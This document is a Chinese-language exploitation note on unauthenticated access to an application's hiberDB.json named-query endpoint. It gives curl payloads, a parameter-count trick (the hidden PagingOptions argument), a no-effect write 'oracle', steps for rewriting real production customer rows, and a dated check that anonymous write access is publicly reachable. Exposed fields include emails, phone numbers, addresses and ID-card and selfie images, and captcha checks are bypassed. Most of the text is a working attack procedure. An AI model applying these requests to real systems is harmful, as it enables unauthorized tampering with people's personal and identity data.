# hiberDB.json：SMD 命名 HQL 查询的匿名调用（含 update_* 写方法）

同族两个端点，别混：

| 端点 | 能力 | 备注 |
|---|---|---|
| `/<module>/services/runtimeService.json` | 通用 ORM `read` / `insert` / `delete`（按实体类名 + Map） | 见 id=511 |
| `/<module>/services/hiberDB.json` | **SMD 里声明的命名查询**，含 `select_*` / `update_*` / `delete_*`（HQL） | 本文 |

两条路径都零鉴权时，合起来 = 匿名增删改。

## 前置条件

- 能访问 `https://<HOST>/<module>/services/hiberDB.json`（应用服务器默认 8090，公网常挂在 443 TLS 反代后的 `/<module>/` 前缀下；两条路径都实测零凭据可达）。
- **无需 Cookie / Authorization / Token / CSRF**；`POST` + `Content-Type: application/json`。
- 后端为 PostgreSQL（HQL 落到 `public.<实体表>`）。
- **方法清单可以匿名拿**：`GET /<module>/services/hiberDB.smd` 直接返回明文 SMD（实测 200，7950B），列出方法名与参数，不必先拿到部署包。精确 HQL 与具名参数顺序可再看 `WEB-INF/classes/com/<pkg>/data/app-queries.ql.xml`，前端 `pages/<Page>/<Page>.a.js` 的 `hiberDB.<method>(...)` 实参只用于核对业务语义。

## 一、调用契约（本条的核心知识点）

```json
{"method":"<smd方法名>","params":[ ... ],"id":<任意整数>}
```

**分发器按 Java 形参总个数校验 params 长度，而不是按 SMD 里列出的业务参数个数。**
Java 侧每个命名查询签名末尾都多一个 `PagingOptions` 形参，SMD 里看不到：

```
params 长度 = SMD 声明的业务标量参数个数 + 1
params[last] = {"maxResults":0,"firstResult":0}   ← 必须是对象，不能是 null
```

这就是为什么"照着 SMD 传 7 个参数"永远得到 `Method "<m>" ("7" args) not found`。

## 二、通道负控：挑一个只读方法

先用返回真实业务数据的 `select_*` 证明端点匿名可用（下例方法本身只有 PagingOptions 一个形参）：

```bash
curl -sS --noproxy '*' -X POST \
  'https://<HOST>/<module>/services/hiberDB.json' \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"select_mensaje_mailcodigo","params":[{"maxResults":5,"firstResult":0}],"id":103}'
```

预期：

```json
{"result":{"asunto":"...Código de Verificación.","mensaje":"Tú código de verificación es: %codigo%"}}
```

判据：HTTP 200 + `result` 是业务字段（模板/枚举/行对象）而非统一占位串。若返回 401/403/302，该 module 单独开了鉴权，换 module 或 pages 路径再试。

## 三、写形状确认：零副作用 oracle（务必先做这步）

用**不存在的 where 主键**调 `update_*`。HQL 会真实执行，影响 0 行，`result` 即受影响行数：

```bash
curl -sS --noproxy '*' -X POST \
  'https://<HOST>/<module>/services/hiberDB.json' \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"update_mail","params":["zznotexist@example.invalid",387,4861248,"zz",true,"Mail","ZZNOTEXIST5095",{"maxResults":0,"firstResult":0}],"id":101}'
```

实测：`HTTP 200 {"result":0}`

> `0` 不是失败：它表示语句下发成功、WHERE 未命中。若语句根本没执行，会得到 NPE 或 `Method ... not found`。

对照实验（用来定位参数个数问题）：

| 变体 | 回显 | 含义 |
|---|---|---|
| 末位传 `null` | `{"error":"java.lang.NullPointerException"}` | 缺 PagingOptions 对象 |
| 只传 7 个标量 | `Method "update_mail" ("7" args) not found` | 少一个形参 |
| 打到 `runtimeService.json` | `Method not found in service "class com.wavemaker.runtime.service.RuntimeService"` | 服务名错了，命名查询在 hiberDB.json |

## 四、参数顺序怎么定

以 `app-queries.ql.xml` 的 HQL 为准，具名参数按 HQL 中出现/绑定顺序排列。示例：

```xml
update_mail = update SolicitudCa s
  set s.email=:email, s.nroarea=:nroarea, s.nrocelular=:nrocelular,
      s.captcha=:captcha, s.terminos=:terminos, s.pantalla=:pantalla
  where s.solicaid=:solicaid
```

对应参数序列（实测可用）：

```
[email, nroarea, nrocelular, captcha, terminos, pantalla, solicaid, PagingOptions]
```

注意与前端 `svar...BeforeUpdate`（`solicaid=main.solicitudId(), email, nroarea, ...`）的**前端调用顺序不同**——以后端 HQL 具名参数顺序为准。

## 五、定向真实行的纪律

1. 先用 `select_*` / runtimeService `read` 只读取出目标主键那一行，确认字段语义。
2. 发 update，`result=1` 即命中。
3. **回读核对**，然后尽量把原值写回（生产客户数据，不做破坏性改动）。
4. 不要用批量 `maxResults` 或空 where 跑写查询。

## 六、影响面

SMD 里同一族的 `update_*` 覆盖同一张业务表的多个字段：邮箱、区号、手机、验证码字段、条款勾选、页面标识、**证件正反面与自拍 base64 影像**、住址与个人信息等（匿名 GET `/<module>/services/hiberDB.smd` 即可拿到全部方法名与参数）。因为写的是业务实体而不是验证码接口，**captcha 触发器/业务校验被整体绕过**：申请单可以在没有前端流程的情况下被任意改写，配合 runtimeService 的 insert/delete 构成完整匿名增删改。

## 七、公网可达性复核（2026-11-09）

- `GET https://<HOST>/<module>/services/hiberDB.smd` → HTTP/2 200，7950B，明文列出 `update_actividad / update_codigosms / update_dnifrente / update_dnidorso / update_domicilio / update_mail` 等写方法及参数。
- `POST https://<HOST>/<module>/services/hiberDB.json` `update_mail`（不存在主键）→ HTTP/2 200 `{"result":0}`。
- 全程无 Cookie / Authorization / Token，公网直连 443，不经内网跳板 ⇒ 写面同样对外暴露。

## 八、失败常见原因

- **`("N" args) not found`**：params 长度 ≠ 业务参数数 + 1。先把 PagingOptions 补到末位。
- **NPE**：末位传了 null / 省略，或 PagingOptions 不是对象。
- **Method not found in service RuntimeService**：打错端点，命名查询在 `hiberDB.json`。
- **401/403/302 login.html**：鉴权是逐 module 配置的，同一主机不同应用可能一个匿名一个要登录。
- **`result:0` 就以为失败了**：这是 HQL 执行成功但 WHERE 未命中，多半是主键类型/值不对（数字主键别加引号）。
- **走本地代理**：一律 `--noproxy '*'`。